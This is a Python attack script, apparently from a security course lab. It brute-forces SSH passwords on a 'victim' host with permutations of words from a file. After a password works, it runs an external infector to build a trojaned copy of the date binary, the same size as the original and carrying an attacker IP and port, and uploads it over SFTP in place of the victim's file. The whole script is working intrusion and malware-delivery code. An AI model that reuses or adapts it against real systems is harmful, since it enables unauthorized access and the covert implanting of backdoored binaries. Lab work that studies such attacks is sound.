#!/usr/bin/env python3
"""Usage: ./crack_attack <Victim IP> <Attacker IP> <Attacker port>"""
import os
os.environ.setdefault("CRYPTOGRAPHY_OPENSSL_NO_LEGACY", "1")

import itertools
import logging
import socket
import subprocess
import sys
import time

import paramiko

logging.getLogger("paramiko").setLevel(logging.CRITICAL)

SSH_CONNECT_RETRIES = 5
SSH_ATTEMPT_DELAY = 1.0
SSH_DEBUG = os.environ.get("CRACK_ATTACK_DEBUG", "") == "1"


def wait_ssh(host: str, port: int = 22, timeout: float = 90.0) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            with socket.create_connection((host, port), timeout=8) as s:
                s.settimeout(3)
                banner = s.recv(256)
                if b"SSH-2.0" in banner:
                    return True
                if b"Exceeded MaxStartups" in banner:
                    time.sleep(5)
                    continue
        except OSError:
            pass
        time.sleep(2)
    return False


def load_words(path: str) -> list[str]:
    with open(path, "r", encoding="utf-8") as f:
        return [ln.strip() for ln in f if ln.strip()]


def _auth_password_transport(host: str, user: str, password: str, timeout: float = 25.0) -> paramiko.Transport:
    """Password-only SSH auth (no pubkey/agent attempts)."""
    sock = socket.create_connection((host, 22), timeout=timeout)
    transport = paramiko.Transport(sock)
    transport.start_client(timeout=timeout)
    transport.auth_password(user, password)
    return transport


def try_password(host: str, user: str, password: str) -> bool:
    """True = auth OK. AuthenticationException = wrong password. Other errors = retry then skip."""
    last_err: BaseException | None = None
    for attempt in range(SSH_CONNECT_RETRIES):
        transport: paramiko.Transport | None = None
        try:
            transport = _auth_password_transport(host, user, password)
            transport.close()
            time.sleep(SSH_ATTEMPT_DELAY)
            return True
        except paramiko.AuthenticationException:
            if transport is not None:
                transport.close()
            time.sleep(SSH_ATTEMPT_DELAY)
            return False
        except Exception as exc:
            last_err = exc
            if transport is not None:
                transport.close()
            if attempt + 1 < SSH_CONNECT_RETRIES:
                wait = 2.0 * (attempt + 1)
                print(
                    f"      SSH busy, retry {attempt + 2}/{SSH_CONNECT_RETRIES} in {wait:.0f}s …",
                    flush=True,
                )
                time.sleep(wait)
                continue
        finally:
            if transport is not None and transport.is_active():
                transport.close()
    if SSH_DEBUG and last_err is not None:
        print(f"      debug: {type(last_err).__name__}: {last_err}", file=sys.stderr, flush=True)
    time.sleep(SSH_ATTEMPT_DELAY)
    return False


def iter_candidate_passwords(words: list[str]):
    """Yield password candidates; try likely lab pairs (csc+2026) first when r=2."""
    r_order = [2] + [r for r in range(1, len(words) + 1) if r != 2]
    word_set = set(words)
    for r in r_order:
        if r == 2 and {"csc", "2026"}.issubset(word_set):
            priority = (("csc", "2026"), ("2026", "csc"))
            seen: set[tuple[str, ...]] = set()
            for pair in priority:
                seen.add(pair)
                yield "".join(pair)
            for perm in itertools.permutations(words, r):
                if perm not in seen:
                    yield "".join(perm)
        else:
            for perm in itertools.permutations(words, r):
                yield "".join(perm)


def upload_infected_date(
    host: str, user: str, password: str, local_path: str, remote_path: str
) -> None:
    """Replace victim date: delete root-owned file first so upload is owned by csc2026."""
    transport = _auth_password_transport(host, user, password, timeout=30.0)
    try:
        sftp = paramiko.SFTPClient.from_transport(transport)
        if sftp is None:
            raise RuntimeError("SFTP not available")
        tmp = remote_path + ".upload"
        for path in (remote_path, tmp):
            try:
                sftp.remove(path)
            except OSError:
                pass
        sftp.put(local_path, tmp)
        sftp.chmod(tmp, 0o755)
        try:
            sftp.remove(remote_path)
        except OSError:
            pass
        sftp.rename(tmp, remote_path)
        sftp.close()
    finally:
        transport.close()


def main() -> int:
    if len(sys.argv) != 4:
        print("Usage: ./crack_attack <Victim IP> <Attacker IP> <Attacker port>", file=sys.stderr)
        return 1
    victim_ip = sys.argv[1]
    attacker_ip = sys.argv[2]
    attacker_port = sys.argv[3]

    victim_dat = "/app/victim.dat"
    if not os.path.isfile(victim_dat):
        print(f"[crack_attack] missing {victim_dat}", file=sys.stderr)
        return 1

    words = load_words(victim_dat)
    user = "csc2026"

    print("[crack_attack] checking victim SSH …", flush=True)
    if not wait_ssh(victim_ip):
        print("[crack_attack] victim SSH unreachable", file=sys.stderr)
        return 1
    print("[crack_attack] victim SSH is up, starting dictionary attack (password-only auth)", flush=True)

    found: str | None = None
    attempt = 0
    for pwd in iter_candidate_passwords(words):
        attempt += 1
        print(f"  [{attempt}] trying: {pwd}", flush=True)
        if try_password(victim_ip, user, pwd):
            found = pwd
            print(f"[crack_attack] *** password found: {pwd} (attempt #{attempt}) ***", flush=True)
            break

    if not found:
        print("[crack_attack] password not found", file=sys.stderr)
        return 1

    app = "/app"
    stub = os.path.join(app, "stub.bin")
    orig_date = "/usr/bin/date"
    out_local = os.path.join(app, "date.infected")
    key = os.path.join(app, "certs", "host.key")
    infector = os.path.join(app, "infector")

    for p in (stub, orig_date, infector, key):
        if not os.path.isfile(p):
            print(f"[crack_attack] missing: {p}", file=sys.stderr)
            return 1

    st_o = os.stat(orig_date)
    openssl_env = {
        **os.environ,
        "OPENSSL_MODULES": "/usr/local/lib/ossl-modules",
        "OPENSSL_CONF": "/usr/local/ssl/openssl.cnf",
    }
    print("[crack_attack] running infector …", flush=True)
    subprocess.check_call(
        [infector, stub, orig_date, out_local, key, attacker_ip, attacker_port],
        env=openssl_env,
    )
    st_i = os.stat(out_local)
    if st_i.st_size != st_o.st_size:
        print(f"[crack_attack] size mismatch orig={st_o.st_size} infected={st_i.st_size}", file=sys.stderr)
        return 1
    print(f"[crack_attack] infected date: {st_i.st_size} bytes (matches original)", flush=True)

    print("[crack_attack] uploading to victim …", flush=True)
    upload_infected_date(victim_ip, user, password=found, local_path=out_local, remote_path="/app/date")
    os.remove(out_local)
    print("[crack_attack] done — /app/date replaced on victim", flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
